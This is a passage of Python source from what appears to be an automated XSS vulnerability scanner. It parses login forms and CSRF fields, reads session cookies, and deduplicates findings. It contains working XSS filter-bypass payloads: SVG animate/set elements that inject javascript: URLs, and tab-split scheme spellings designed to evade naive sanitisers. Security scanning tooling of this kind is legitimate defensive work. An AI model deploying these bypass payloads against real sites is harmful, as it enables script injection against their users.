        return False
    return bool(_LOGIN_PATH.search(b.path or ""))


def _form_fields(page: str) -> List[str]:
    """Every named field in the first form that asks for a password."""
    best: List[str] = []
    for block in re.findall(r"<form\b.*?</form>", page or "", re.S | re.I):
        names = re.findall(
            r"<(?:input|textarea|select)\b[^>]*\bname=[\"']?([A-Za-z0-9_\-\[\]]+)", block, re.I
        )
        if not names:
            continue
        lowered = block.lower()
        if any(h in lowered for h in _LOGIN_HINTS):
            return list(dict.fromkeys(names))
        if not best:
            best = list(dict.fromkeys(names))
    return best


def _is_fragment_name(name: str) -> bool:
    """Whether a parameter name is the URL-hash pseudo-parameter."""
    return name in ("#fragment", "fragment", "#")


def _hidden_values(page: str) -> dict:
    """Every ``type=hidden`` value the page asks to be posted back.

    A login form's only required hidden field is usually a CSRF token, but it is
    read generically: whatever the page put there is what the server will check.
    """
    out: dict = {}
    for tag in re.findall(r"<input\b[^>]*>", page or "", re.I):
        if not re.search(r"\btype\s*=\s*[\"']?hidden", tag, re.I):
            continue
        name = re.search(r"\bname\s*=\s*[\"']?([^\"'\s>]+)", tag, re.I)
        if not name:
            continue
        value = re.search(r"\bvalue\s*=\s*(?:\"([^\"]*)\"|'([^']*)'|([^\s>]+))", tag, re.I)
        out[name.group(1)] = (value.group(1) or value.group(2) or value.group(3) or "") if value else ""
    return out


def _user_field(fields: List[str]) -> str:
    for name in fields:
        if name.lower() in ("username", "user", "email", "emailaddress", "login", "userid"):
            return name
    return next((f for f in fields if f.lower() not in _LOGIN_HINTS), "")


def _pass_field(fields: List[str]) -> str:
    return next((f for f in fields if any(h in f.lower() for h in _LOGIN_HINTS)), "")


def _jar_cookies(client) -> dict:
    """Read the session out of the client's jar as ``name -> value``."""
    try:
        jar = client._session.cookie_jar  # type: ignore[union-attr]
        return {c.key: c.value for c in jar}
    except Exception:
        return {}


# Attributes whose *value* a browser still acts on after it has stripped every
# event handler and every ``href``/``xlink:href``. SVG animation is the only
# markup family where that is true: the animator rewrites another attribute at
# run time, so the scheme never appears in any attribute the filter inspects.
# ``attributeName`` names the target and ``values`` (or ``from``/``to``) carries
# it, both of which a blocklist keyed on dangerous attribute *names* lets pass.
_ANIMATED_ATTR_PAYLOADS = (
    '<svg><a><animate attributeName=href values={call} />'
    "<text x=20 y=20>go</text></a></svg>",
    "<svg><a><animate attributeName=href values={call} />"
    "<text x=20 y=20>go</text></a></svg>",
    '<svg><a><set attributeName=href to={call} />'
    "<text x=20 y=20>go</text></a></svg>",
    "<svg><a><animate attributeName=href from={call} />"
    "<text x=20 y=20>go</text></a></svg>",
)

# The scheme spellings a naive value filter compares against ``javascript:``.
# The browser collapses tabs and newlines before it decides the scheme, so
# either survives a filter that only lowercases the string.
_SCHEME_SPELLINGS = ("javascript:", "java\tscript:", "JAVASCRIPT:")


def _needs_activation(payload: str) -> bool:
    """True when the payload only runs after a user gesture.

    An ``<a href>`` animated by SVG has no handler to fire: the browser runs the
    scheme when the link is *clicked*. The confirmer must know that, because a
    page that loads this payload and does nothing looks identical to a page that
    rejected it.
    """
    return "animate attributeName=href" in payload or "set attributeName=href" in payload


def _allowlist_attr_payloads(marker: str) -> List[str]:
    """Payloads that need no surviving event handler, ordered by likely success.

    Used when the allowlist probe finds a permitted element but no permitted
    handler: at that point the filter is known to be vetting attribute *names*,
    and the only markup left is one whose value a browser still obeys.
    """
    call = f"javascript:alert('{marker}')"
    out: List[str] = []
    for spelling in _SCHEME_SPELLINGS:
        value = call if spelling == "javascript:" else spelling + f"alert('{marker}')"
        out += [tpl.format(call=value) for tpl in _ANIMATED_ATTR_PAYLOADS]
    seen: set = set()
    return [p for p in out if not (p in seen or seen.add(p))]


def _csp_page_key(url: str) -> str:
    """Canonical per-page key for CSP caching: scheme://host/path.

    CSP is a response header that in practice depends on the path, not the query
    string. Keying on the path alone lets the main page and its query-bearing
    findings share one lookup (and one header fetch) instead of one per payload.
    """
    from urllib.parse import urlsplit, urlunsplit

    p = urlsplit(url or "")
    return urlunsplit((p.scheme, (p.netloc or "").lower(), p.path or "/", "", ""))


def _finding_key(f: XSSFinding) -> str:
    """Identity of a reported vulnerability, marker-independent.

    Each confirmation attempt carries its own ``ixm…`` marker, so keying on the
    raw payload makes one discovering parameter look like N distinct findings.
    The identity of the flaw is the endpoint, the parameter and the context it
    lands in; the payload is evidence, not identity.
    """
    from urllib.parse import urlparse

    # Normalise the endpoint: an empty path and "/" are the same resource
    # (``host?s=`` vs ``host/?s=``), so they must key alike or one flaw is
    # reported twice. The host is part of the endpoint's identity - leaving it
    # out collapses same-path findings across different hosts/subdomains during
    # a crawl, dropping real results.
    parsed = urlparse(f.url) if f.url else None
    netloc = (parsed.netloc or "").lower() if parsed else ""
    path = ((parsed.path or "/") if parsed else "").rstrip("/") or "/"
    payload = re.sub(r"ixm[0-9a-f]{6,}", "ixm*", f.payload or "")
    return (
        f"{netloc}|{path}|{f.parameter}|{f.method}|{payload}|"
        f"{f.vulnerability_type}|{f.context.value}"
    )


def _is_new_finding(existing: List[XSSFinding], finding: XSSFinding) -> bool:
    key = _finding_key(finding)
    return all(_finding_key(e) != key for e in existing)


def _dedupe_findings(findings: List[XSSFinding]) -> List[XSSFinding]:
    out: List[XSSFinding] = []
    seen: set = set()
    for f in findings:
        k = _finding_key(f)
        if k in seen:
            continue
        seen.add(k)
        out.append(f)
    return out


def result_to_json(result: ScanResult) -> str:
    return json.dumps(result.to_dict(), indent=2)
